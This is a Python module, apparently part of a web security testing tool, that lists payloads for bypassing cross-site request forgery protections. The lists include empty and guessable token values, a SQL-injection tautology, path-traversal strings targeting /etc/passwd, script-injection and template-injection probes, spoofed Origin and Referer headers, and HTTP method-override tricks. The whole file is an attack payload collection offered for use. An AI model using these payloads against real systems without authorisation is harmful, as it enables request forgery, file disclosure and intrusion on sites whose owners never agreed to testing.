"""CSRF Standard Payloads"""
from typing import List

TOKEN_BYPASS: List[str] = [
    "", " ", "null", "undefined", "0", "false", "true",
    "test", "csrf", "token", "{{csrf_token}}", "${csrf_token}",
    "%s", "%d", "%x", "' OR '1'='1", "admin", "guest",
]

TOKEN_MANIPULATION: List[str] = [
    "A" * 32, "A" * 64, "A" * 128, "A" * 256,
    "0" * 32, "1" * 32, "f" * 32,
    "../../etc/passwd", "../../../etc/passwd",
    "<script>alert(1)</script>", "javascript:alert(1)",
    "'\"<>", "{{7*7}}", "${7*7}",
]

HEADER_BYPASS: List[str] = [
    "X-Requested-With: XMLHttpRequest",
    "X-Requested-With: fetch",
    "Origin: null",
    "Origin: file://",
    "Origin: http://localhost",
    "Origin: https://trusted-domain.com",
    "Referer: https://trusted-domain.com",
    "Referer: null",
    "Content-Type: application/json",
    "Content-Type: text/plain",
]

METHOD_OVERRIDE: List[str] = [
    "_method=POST", "_method=PUT", "_method=DELETE", "_method=PATCH",
    "X-HTTP-Method-Override: PUT", "X-HTTP-Method-Override: DELETE",
    "X-HTTP-Method: PUT", "X-Method-Override: DELETE",
]

CONTENT_TYPE_BYPASS: List[str] = [
    "application/x-www-form-urlencoded",
    "multipart/form-data",
    "text/plain",
    "application/json",
    "application/xml",
]

def get_all_payloads() -> List[str]:
    return TOKEN_BYPASS + TOKEN_MANIPULATION + HEADER_BYPASS + METHOD_OVERRIDE + CONTENT_TYPE_BYPASS

__all__ = ['TOKEN_BYPASS', 'TOKEN_MANIPULATION', 'HEADER_BYPASS', 'METHOD_OVERRIDE', 'CONTENT_TYPE_BYPASS', 'get_all_payloads']
